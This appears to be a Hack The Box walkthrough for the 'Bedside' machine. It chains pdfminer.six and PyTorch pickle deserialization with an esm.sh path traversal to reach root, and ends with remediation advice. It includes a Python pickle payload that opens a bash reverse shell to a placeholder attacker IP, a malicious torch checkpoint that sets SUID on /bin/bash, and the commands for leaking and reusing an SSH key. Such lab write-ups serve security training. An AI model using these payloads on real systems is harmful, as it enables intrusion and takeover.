---
title: "Bedside — Hack The Box Walkthrough"
description: "Complete walkthrough of HTB Bedside: vhost discovery (research.bedside.htb), exploiting pdfminer.six deserialization (CVE-2025-64512) via uploaded PDF + pickle.gz for a container shell, pivoting out via esm.sh path traversal (CVE-2025-59341), and escalating to root via PyTorch torch.load() deserialization (CVE-2025-58756)."
pubDate: 2026-07-25
platform: "Hack The Box"
os: "Linux"
difficulty: "Medium"
category: "Web & Container Escape"
order: 6
tags: ["htb", "linux", "vhost", "deserialization", "pdfminer", "pytorch", "lfi"]
---

## 1. Introduction

**Bedside** is an advanced multi-stage Linux machine chaining **three modern deserialization and path-traversal vulnerabilities**: an upload parser bug inside a Docker container, a localhost web-bundler traversal leaking an SSH key, and a shared-volume PyTorch model checkpoint loaded by a `sudo`-permitted script as `root`.

This box is a textbook example of why **chained trust boundaries** matter: no single misconfiguration hands over root, but each flaw dismantles the assumption protecting the next layer.

---

## 2. Complete Attack Chain

```text
External Attacker
          |
          v
  VHost Fuzzing (ffuf) -> research.bedside.htb
   File Upload (PDF + .pickle.gz)
          |
          v
  pdfminer.six CMap Deserialization (CVE-2025-64512)
   Reverse Shell -> datawrangler (Docker Container)
          |
          v
  Internal Service (:3000 — esm.sh)
   Path Traversal / LFI (CVE-2025-59341)
          |
          v
  Leaked Host SSH Private Key (developer)
   SSH Login -> Host Access + user.txt
          |
          v
  Shared Writable Model Dir + sudo train script
   PyTorch torch.load() Deserialization (CVE-2025-58756) -> root
```

---

## 3. Reconnaissance & VHost Discovery

Run a full TCP scan:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/bedside
```

Results show ports **`22` (SSH)** and **`80` (Apache)** open, with **`3000`** filtered externally.

Add `bedside.htb` to `/etc/hosts` and fuzz virtual hosts with `ffuf`:

```bash
echo "<TARGET_IP> bedside.htb" | sudo tee -a /etc/hosts

ffuf -u http://bedside.htb/ -H "Host: FUZZ.bedside.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -fs <BASELINE_SIZE> -t 40
```

This reveals **`research.bedside.htb`**. Add it to `/etc/hosts` and inspect the site—it presents a medical-imaging upload portal noting that the following formats are accepted:

```text
jpeg, jpg, png, bmp, tiff, dcm, pdf, archives
```

---

## 4. Initial Foothold: `pdfminer.six` Deserialization (`CVE-2025-64512`)

Testing invalid uploads reveals an error message disclosing the **server's absolute upload path**. Because the backend parses uploaded PDFs using a vulnerable version of **`pdfminer.six`**, it is susceptible to **`CVE-2025-64512`**:

1. `pdfminer.six` loads custom font **`/Encoding` (CMap)** entries from files referenced inside a PDF by calling Python's unsafe **`pickle.load()`** on gzipped `.pickle.gz` files.
2. Upload a crafted **`.pickle.gz`** payload containing a `__reduce__` reverse shell trigger.
3. Upload a crafted **PDF** whose font `/Encoding` CMap references the uploaded `.pickle.gz` path disclosed earlier.

Example payload generator:

```python
import gzip, pickle, os

class Exploit:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'"
        return (os.system, (cmd,))

with gzip.open("evil.pickle.gz", "wb") as f:
    pickle.dump(Exploit(), f)
```

Start a listener (`nc -lvnp 4444`), upload `evil.pickle.gz` followed by the referencing PDF, and catch the shell as **`datawrangler`** inside a Docker container.

---

## 5. Pivoting Out of the Container (`CVE-2025-59341`)

Enumerate internal network services inside the container:

```bash
ss -lntp
ip addr
```

Port **`3000`** is running an internal service (an `esm.sh` instance) vulnerable to **path traversal / LFI (`CVE-2025-59341`)**. Leverage the traversal to read sensitive files—specifically the host/developer **SSH private key** (`/home/developer/.ssh/id_rsa`).

Save the key locally, lock permissions, and authenticate as **`developer`**:

```bash
chmod 600 developer_id_rsa
ssh -i developer_id_rsa developer@bedside.htb
cat ~/user.txt
```

---

## 6. Privilege Escalation to `root`: PyTorch Checkpoint Deserialization (`CVE-2025-58756`)

Check sudo permissions as `developer`:

```bash
sudo -l
```

`developer` is permitted to run a **MONAI / PyTorch model training Python script** as `root`. Reading the script reveals that it automatically picks up and loads the newest `.pt` checkpoint from a **shared writable datastore directory** using **`torch.load()`** without safe `weights_only=True` enforcement (affected by **`CVE-2025-58756`**).

### Why `torch.load()` Equals Arbitrary Code Execution

PyTorch `.pt` / `.pth` checkpoints are zip archives containing **Python pickle streams** by default. Unpickling an untrusted `.pt` file executes arbitrary Python code via `__reduce__` in the security context of the loading process—here, **`root`**.

Craft a malicious checkpoint with a newer timestamp inside the writable directory (either from your host or via the container user with write permissions):

```python
import torch, os

class RootPayload:
    def __reduce__(self):
        return (os.system, ("chmod +s /bin/bash",))

torch.save(RootPayload(), "<SHARED_DATASTORE>/model_latest.pt")
```

Run the permitted `sudo` training script as `developer`. When `torch.load()` deserializes `model_latest.pt`, it executes `chmod +s /bin/bash` as `root`. Spawn your root shell:

```bash
/bin/bash -p
id && cat /root/root.txt
```

---

## 7. Key Takeaways & Defensive Remediation

1. **Never Unpickle Untrusted Data**: Both `pdfminer.six` (`.pickle.gz` CMap files) and PyTorch (`torch.load()`) suffered RCE through unsafe pickle deserialization. Always use `weights_only=True` in PyTorch (or **safetensors**) and keep parser libraries updated.
2. **Avoid Detailed Path Disclosures**: Validation errors should never echo absolute server filesystem paths back to callers.
3. **Treat Shared Container Volumes as Untrusted**: Any writable bind-mount shared with a host-side `root` process is a direct container-escape primitive.
